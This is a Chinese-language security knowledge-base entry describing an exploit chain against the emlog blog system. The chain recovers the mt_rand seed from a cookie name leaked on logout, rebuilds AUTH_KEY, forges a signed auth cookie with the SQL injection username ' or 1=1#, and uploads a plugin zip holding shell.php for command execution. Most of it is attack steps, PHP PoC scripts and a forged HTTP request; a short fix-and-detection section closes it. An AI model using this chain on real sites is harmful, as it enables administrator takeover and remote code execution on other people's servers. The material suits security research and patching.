---
id: web-generic-auth-emlog-authkey-mt-seed-cookie-forgery
title: emlog AUTH_KEY 恢复与签名 Cookie 伪造：登出泄露 AUTH_COOKIE_NAME 反推 mt_rand 种子，username SQL 注入接管后台
type: scenario
domain: web
path: web/generic/auth/cookie
technique: emlog-authkey-mt-seed-cookie-forgery
tags:
- php
- emlog
- authkey
- cookie-forgery
- mt-rand
- php-mt-seed
- seed-recovery
- sql-injection
- auth-bypass
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1070
  verified_at: '2026-12-11T17:55:57+08:00'
  notes: 已对照原文及15张图核对；修正AUTH_KEY字符集为72(!@#$%^&*()共10个特殊字符,mt_rand(0,71))及HTTP请求路径为/admin/./plugin.php；种子恢复skip对齐、双层HMAC、or 1=1# SQLi、插件zip上传getshell与图一致；原文仅Pro 2.5.3实测,未标受影响区间,versions留空正确
url: /docs/web/generic/auth/cookie/web-generic-auth-emlog-authkey-mt-seed-cookie-forgery/
draft: false
kb_aliases:
- emlog 签名爆破
- emlog AUTH_KEY 恢复
- EM_AUTHCOOKIE 伪造
- AUTH_COOKIE_NAME 泄露
- php_mt_seed 爆 MT 种子
- emlog 认证 cookie 伪造
---

## 一句话结论

emlog 安装时在同一 mt_rand 序列中先生成 `AUTH_KEY` 的 32 位随机部分、后生成 `AUTH_COOKIE_NAME` 的 32 位随机后缀；后者作为 cookie 名会在登出（无需登录）响应的 `Set-Cookie` 中原样暴露。攻击者用 php_mt_seed 从这 32 个字符反推 MT 种子（前面补 32 组 skip），回放得到 AUTH_KEY 的随机部分，再拼上安装时 UA 的 md5 恢复完整 AUTH_KEY，即可对任意 username 计算合法 HMAC 伪造认证 cookie；而验签后的 username 又被直接拼接进 SQL，用 `' or 1=1#` 取到管理员行完成鉴权绕过，进后台传插件 zip 即可 getshell。

## 原理

- **密钥与 cookie 名同源**：安装脚本生成 `config.php` 时写入 `AUTH_KEY = getRandStr(32) . md5(getUA())` 与 `AUTH_COOKIE_NAME = 'EM_AUTHCOOKIE_' . getRandStr(32, false)`。两段随机串由同一次安装请求中未重新播种的 mt_rand 流连续产生（AUTH_KEY 先、cookie 名后）：`getRandStr` 的每个字符都是 `chars[mt_rand(0, 61)]`（AUTH_KEY 用的默认形态额外包含特殊字符 `!@#$%^&*()`，字符集 72）。
- **可观测输出泄露**：登出逻辑执行 `setcookie(AUTH_COOKIE_NAME, ' ', time() - 31536000, '/')`，响应头 `Set-Cookie: EM_AUTHCOOKIE_<32位随机串>=...` 直接把 cookie 名写出；登录响应同样携带。登出接口不要求已登录，等于匿名向攻击者交出 32 个 mt_rand 输出的字符映射。
- **种子恢复（php_mt_seed）**：把随机串每个字符映射为该字符集内的下标（0-61），拼成 php_mt_seed 的约束串。由于 AUTH_KEY 的 32 次抽取发生在 cookie 名之前，需在约束串前加 32 组 `0 0 0 0`（skip/通配占位）让匹配对齐到 cookie 名对应的状态位置，爆破出 MT 种子（原文示例 2430606281）。
- **重建 AUTH_KEY**：对恢复出的种子 `mt_srand(seed)`，前 32 次 `mt_rand(0, 71)` 按 72 字符集取字符得到 AUTH_KEY 随机部分；再拼接安装时浏览器 User-Agent 的 md5（安装脚本固定取当时的 UA，可用常见浏览器 UA 字典枚举/猜测）。
- **签名算法**：认证 cookie 形如 `username|expiration|hmac`，其中 `$key = hash_hmac('md5', username|expiration, AUTH_KEY)`，`$hmac = hash_hmac('md5', username|expiration, $key)`。expiration 取 0 时 `empty($expiration)` 为真，跳过过期判断分支。持有 AUTH_KEY 即可对任意用户名重新签名。
- **验签后 SQL 注入**：`validateAuthCookie` 验签通过后调用 `getUserDataByLogin($username)`，执行 `SELECT * FROM emlog_user WHERE username = '$account' AND state = 0`，用户名直接拼接未转义；把签名用户名设为 `' or 1=1#` 即恒真，返回表内第一个正常用户（通常是管理员），鉴定结果被当作登录身份。
- **RCE**：拿到管理员会话后使用后台“插件扩展 → 安装插件”上传 zip，插件目录位于 Web 根下（`content/plugins/<name>/`），包内放 `shell.php` 后直接访问即执行。

## 触发条件

- 目标为存在该实现的 emlog 版本（原文在 Pro 2.5.3 验证，作者称之前多个版本同样有此问题）；
- 登出/登录接口可访问，攻击者能读到 `Set-Cookie` 中 `EM_AUTHCOOKIE_` 后的 32 位随机串；
- 能承受 php_mt_seed 的爆破开销，且能确定或枚举安装时所使用浏览器的 UA（其 md5 构成 AUTH_KEY 后缀）；
- 目标后台具备插件上传功能（伪造管理员会话后使用）。

## 利用步骤

1. 匿名请求登出接口（如 `GET /admin/account.php?action=logout`），从 302 响应的 `Set-Cookie: EM_AUTHCOOKIE_<随机串>=...` 提取 32 位随机串。
2. 写脚本把随机串逐字符映射为字符集下标，生成 php_mt_seed 约束串，并在最前补 32 组 `0 0 0 0` 作为 skip。
3. 运行 `php_mt_seed <约束串>` 得到候选种子；用目标版本的字符集回放，得到 AUTH_KEY 随机部分。
4. 枚举常见浏览器 UA 的 md5 拼到随机部分之后，得到候选 AUTH_KEY。
5. 用双层 HMAC 对 `username=' or 1=1#`、`expiration=0` 计算签名，构造 Cookie 请求 `/admin/`（原文实践需带 Referer）。
6. 验证返回后台页面后，上传含 `shell.php` 的插件 zip，访问 `/content/plugins/<插件名>/shell.php` 执行命令。

## PoC

生成 php_mt_seed 约束串（PHP，字符集以目标版本 getRandStr 为准）：

```php
<?php
$chars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
$pass  = 'RbAWvNJZ5YMeZLGMr56lfjValO3yqYlr'; // 登出 Set-Cookie 中 cookie 名的随机串
$s = '';
for ($i = 0; $i < strlen($pass); $i++) {
    $n = strpos($chars, $pass[$i]);
    $s .= "$n $n 0 61  ";
}
echo str_repeat('0 0 0 0  ', 32) . $s . "\n"; // 前置 32 组 skip 对齐 AUTH_KEY 之后的输出
```

回放种子并伪造 cookie：

```php
<?php
$seed = 2430606281; // php_mt_seed 恢复的种子
mt_srand($seed);
$chars68 = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()';
$rand = '';
for ($i = 0; $i < 32; $i++) {
    $rand .= substr($chars68, mt_rand(0, strlen($chars68) - 1), 1);
}
foreach (['<安装时UA>', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36'] as $ua) {
    $auth_key = $rand . md5($ua);
    $username = "' or 1=1#";
    $expiration = 0;
    $key  = hash_hmac('md5', $username . '|' . $expiration, $auth_key);
    $hash = hash_hmac('md5', $username . '|' . $expiration, $key);
    echo $username . '|' . $expiration . '|' . $hash . "\n";
}
```

```http
GET /admin/./plugin.php?error_b=1 HTTP/1.1
Host: target
Cookie: EM_AUTHCOOKIE_RbAWvNJZ5YMeZLGMr56lfjValO3yqYlr=<' or 1=1#|0|<hmac>>
Referer: http://target/admin/
```

## 变体与关联

- 关联（同一“可见随机串 → mt_rand 种子 → 签名密钥恢复”原语）：[[crypto-prng-dzzoffice-authkey-mt-seed-recovery-file-write-rce]]；cookie 签名伪造族：[[web-generic-auth-cookie-php-serialized-signature-forge]]、[[web-generic-auth-kyxscms-cookie-data-auth-sign-forgery]]。
- 变体：AUTH_KEY 后缀的 md5(UA) 可用常见浏览器 UA 字典枚举；若安装 UA 未知，可结合站点统计/日志习惯缩小范围；php_mt_seed 的 skip 长度按“先于目标随机串生成的 unknown 抽取次数”调整。
- 后续 sink 变体：后台插件/模板上传、ADMIN_PATH_CODE 地址、后台 SQL 执行点等；username 注入本身亦可用报错函数外带数据（如 updatexml）。
- 同族失效前提：若目标用 CSPRNG（random_bytes）生成密钥、或 cookie 名与密钥不再同源、或 DB 查询改用参数化，则本链不成立。

## 检测与防御

- 修复：签名密钥改用 `random_bytes` 等 CSPRNG 生成，禁止用 mt_rand 产生安全材料；数据库查询参数化，username 不得拼接；升级修复后的 emlog 版本。
- 减少泄露：不要把密钥原像放进客户端可见位置（cookie 名也会被响应头暴露）；登出响应不应回显完整 cookie 名。
- 加固：管理员 UA 的 md5 附加项不构成有效秘密，不能作为安全边界；后台插件上传做签名/权限校验；监控 `/admin/` 请求中 Cookie 令牌含 SQL 关键字或 `|0|` 形态的异常。
- 检测：登录/登出接口被匿名高频访问且 UA 与安装 UA 不一致；`content/plugins/` 下新增 php 文件；Web 日志出现 `EM_AUTHCOOKIE_` 与 `or 1=1` 同现。
